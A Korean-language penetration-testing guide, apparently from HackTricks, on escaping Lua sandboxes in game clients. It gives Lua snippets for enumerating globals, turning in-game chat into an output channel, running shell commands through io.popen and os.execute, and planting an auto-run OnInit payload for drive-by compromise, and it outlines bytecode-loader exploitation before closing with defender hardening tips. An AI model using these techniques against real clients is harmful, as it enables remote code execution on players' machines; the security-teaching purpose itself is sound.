# <span class="translation-source-anchor" id="bypass-lua-sandboxes-embedded-vms-game-clients"></span>Lua 샌드박스 우회(내장 VM, 게임 클라이언트)

{{#include ../../../banners/hacktricks-training.md}}

이 페이지에서는 애플리케이션(특히 게임 클라이언트, 플러그인 또는 앱 내 스크립팅 엔진)에 내장된 Lua "샌드박스"를 열거하고 탈출하기 위한 실용적인 기법을 모았습니다. 많은 엔진이 제한된 Lua 환경을 제공하지만, 임의의 명령 실행을 가능하게 하거나 바이트코드 로더가 노출된 경우 네이티브 메모리 손상까지 일으킬 수 있는 강력한 전역 변수에 접근할 수 있도록 내버려 둡니다.

핵심 아이디어:
- VM을 알 수 없는 환경으로 간주하고 _G를 열거해 어떤 위험한 프리미티브에 접근할 수 있는지 확인하세요.
- stdout/print가 차단되어 있다면 VM 내부의 UI/IPC 채널을 출력 대상으로 악용해 결과를 확인하세요.
- io/os가 노출되어 있다면 대개 직접 명령을 실행할 수 있습니다(io.popen, os.execute).
- load/loadstring/loadfile이 노출되어 있다면 조작된 Lua 바이트코드를 실행해 일부 버전에서 메모리 안전성을 무너뜨릴 수 있습니다(≤5.1에서는 검증기를 우회할 수 있고, 5.2에서는 검증기가 제거됨). 이를 통해 고급 익스플로잇이 가능합니다.

## <span class="translation-source-anchor" id="enumerate-the-sandboxed-environment"></span>샌드박스 환경 열거하기

- 접근 가능한 테이블/함수를 파악하려면 전역 환경을 덤프하세요:

```lua
-- Minimal _G dumper for any Lua sandbox with some output primitive `out`
local function dump_globals(out)
  out("=== DUMPING _G ===")
  for k, v in pairs(_G) do
    out(tostring(k) .. " = " .. tostring(v))
  end
end
```

- print()를 사용할 수 없다면 VM 내부 채널을 다른 용도로 활용하세요. 다음은 사운드 호출 후에만 채팅 출력이 가능한 MMO 주택 스크립트 VM의 예로, 안정적인 출력 함수를 구성합니다:<sup>[[1]](#references)</sup>

```lua
-- Build an output channel using in-game primitives
local function ButlerOut(label)
  -- Some engines require enabling an audio channel before speaking
  H.PlaySound(0, "r[1]") -- quirk: required before H.Say()
  return function(msg)
    H.Say(label or 1, msg)
  end
end

function OnMenu(menuNum)
  if menuNum ~= 3 then return end
  local out = ButlerOut(1)
  dump_globals(out)
end
```

대상에 맞게 이 패턴을 일반화하세요. 문자열을 받는 텍스트 상자, 토스트 알림, 로거 또는 UI 콜백은 무엇이든 정찰용 stdout으로 사용할 수 있습니다.

## <span class="translation-source-anchor" id="direct-command-execution-if-ioos-is-exposed"></span>io/os가 노출된 경우 직접 명령 실행

샌드박스에서 표준 라이브러리 io 또는 os를 여전히 사용할 수 있다면, 곧바로 명령을 실행할 수 있을 가능성이 큽니다:

```lua
-- Windows example
io.popen("calc.exe")

-- Cross-platform variants depending on exposure
os.execute("/usr/bin/id")
io.popen("/bin/sh -c 'id'")
```

Notes:

- 실행은 클라이언트 프로세스 내부에서 이루어집니다. 외부 디버거를 차단하는 많은 안티치트/안티디버깅 계층도 VM 내부의 프로세스 생성을 막지는 못합니다.
- 다음도 확인하세요: package.loadlib(임의의 DLL/.so 로드), 네이티브 모듈을 사용하는 require, LuaJIT의 ffi(있는 경우), 그리고 VM 내부에서 권한을 높일 수 있는 debug 라이브러리.

## <span class="translation-source-anchor" id="zero-click-triggers-via-auto-run-callbacks"></span>자동 실행 콜백을 통한 제로 클릭 트리거

호스트 애플리케이션이 클라이언트에 스크립트를 푸시하고 VM이 자동 실행 후크(예: OnInit/OnLoad/OnEnter)를 노출한다면, 스크립트가 로드되는 즉시 드라이브 바이 침해가 발생하도록 페이로드를 배치하세요:<sup>[[1]](#references)</sup>

```lua
function OnInit()
  io.popen("calc.exe") -- or any command
end
```

이에 해당하는 콜백(OnLoad, OnEnter 등)은 스크립트가 전송되어 클라이언트에서 자동으로 실행되는 경우 이 기법을 일반화하는 데 사용할 수 있습니다.

## <span class="translation-source-anchor" id="dangerous-primitives-to-hunt-during-recon"></span>정찰 중 찾아야 할 위험한 프리미티브

_G를 열거할 때 특히 다음을 찾아보세요:
- io, os: io.popen, os.execute, 파일 입출력, 환경 접근.
- load, loadstring, loadfile, dofile: 소스 또는 바이트코드를 실행합니다. 신뢰할 수 없는 바이트코드 로드를 지원합니다.
- package, package.loadlib, require: 동적 라이브러리 로딩 및 모듈 인터페이스.
- 디버그: setfenv/getfenv(≤5.1), getupvalue/setupvalue, getinfo 및 훅.
- LuaJIT 전용: ffi.cdef, ffi.load를 사용해 네이티브 코드를 직접 호출합니다.

간단한 사용 예(접근 가능한 경우):

Lua의 로더 API는 버전마다 달라졌습니다. Lua 5.1에서 `load`는 리더 함수에서 읽고 `loadstring`은 문자열에서 읽습니다. Lua 5.2의 `load`는 문자열이나 리더 함수를 모두 받을 수 있으며, 이에 해당하는 `loadstring`은 더 이상 사용되지 않습니다.<sup>[[5]](#references)[[6]](#references)</sup>

```lua
-- Lua 5.2+ source loader; Lua 5.1 use loadstring("return 1+1")
local f = load("return 1+1")
print(f()) -- 2

-- Lua 5.1 string/bytecode loader
local bc = string.dump(function() return 0x1337 end)
local g = loadstring(bc) -- in 5.1 may run precompiled bytecode
print(g())

-- Load native library symbol (if allowed)
local mylib = package.loadlib("./libfoo.so", "luaopen_foo")
local foo = mylib()
```

## <span class="translation-source-anchor" id="optional-escalation-abusing-lua-bytecode-loaders"></span>선택적 단계 상승: Lua 바이트코드 로더 악용

load/loadstring/loadfile은 사용할 수 있지만 io/os가 제한된 경우, 조작된 Lua 바이트코드를 실행하면 메모리 노출 및 손상 원시 기능으로 이어질 수 있습니다. 주요 사실:
- Lua ≤ 5.1에는 알려진 우회 방법이 있는 바이트코드 검증기가 포함되어 있었습니다.<sup>[[4]](#references)</sup>
- Lua 5.2에서는 검증기가 완전히 제거되었습니다(공식 입장: 애플리케이션은 사전 컴파일된 청크를 거부하면 됩니다). 따라서 바이트코드 로딩을 금지하지 않으면 공격 표면이 넓어집니다.<sup>[[2]](#references)[[3]](#references)</sup>
- 일반적인 흐름: VM 내부 출력을 통해 포인터를 유출하고, 타입 혼동을 일으키는 바이트코드를 작성한 다음(예: FORLOOP 또는 다른 옵코드 관련), 임의 읽기/쓰기 또는 네이티브 코드 실행으로 전환합니다.<sup>[[2]](#references)[[4]](#references)</sup>

이 경로는 엔진 및 버전에 따라 다르며 RE가 필요합니다. 심층 분석, 익스플로잇 원시 기능 및 게임의 가젯 예시는 참고 자료를 참조하세요.

## <span class="translation-source-anchor" id="detection-and-hardening-notes-for-defenders"></span>탐지 및 보안 강화 참고 사항(방어자용)

- 서버 측: 사용자 스크립트를 거부하거나 다시 작성하고, 안전한 API를 허용 목록에 추가하며, io, os, load/loadstring/loadfile/dofile, package.loadlib, debug, ffi를 제거하거나 빈 바인딩으로 연결합니다.
- 클라이언트 측: Lua를 최소한의 _ENV로 실행하고, 바이트코드 로딩을 금지하며, 엄격한 바이트코드 검증기 또는 서명 확인을 다시 적용하고, 클라이언트 프로세스에서 프로세스 생성을 차단합니다.
- 텔레메트리: 스크립트 로드 직후 gameclient → 자식 프로세스 생성이 발생하면 경고하고, UI/채팅/스크립트 이벤트와 연관 지어 분석합니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [유령이 출몰하는 집: AION 클라이언트(주택 Lua VM)의 10년 된 원격 코드 실행 취약점](https://appsec.space/posts/aion-housing-exploit/)
- [2] [바이트코드 분석: Factorio의 Lua 보안 결함 파헤치기](https://memorycorruption.net/posts/rce-lua-factorio/)
- [3] [lua-l(2009): 바이트코드 검증기 제거에 관한 논의](https://web.archive.org/web/20230308193701/https://lua-users.org/lists/lua-l/2009-03/msg00039.html)
- [4] [Lua 5.1 바이트코드 악용(검증기 우회 및 참고 사항을 담은 gist)](https://gist.github.com/ulidtko/51b8671260db79da64d193e41d7e7d16)
- [5] [Lua 5.1 참조 설명서](https://www.lua.org/manual/5.1/manual.html#pdf-loadstring)
- [6] [Lua 5.2 참조 설명서](https://www.lua.org/manual/5.2/manual.html#pdf-load)

{{#include ../../../banners/hacktricks-training.md}}
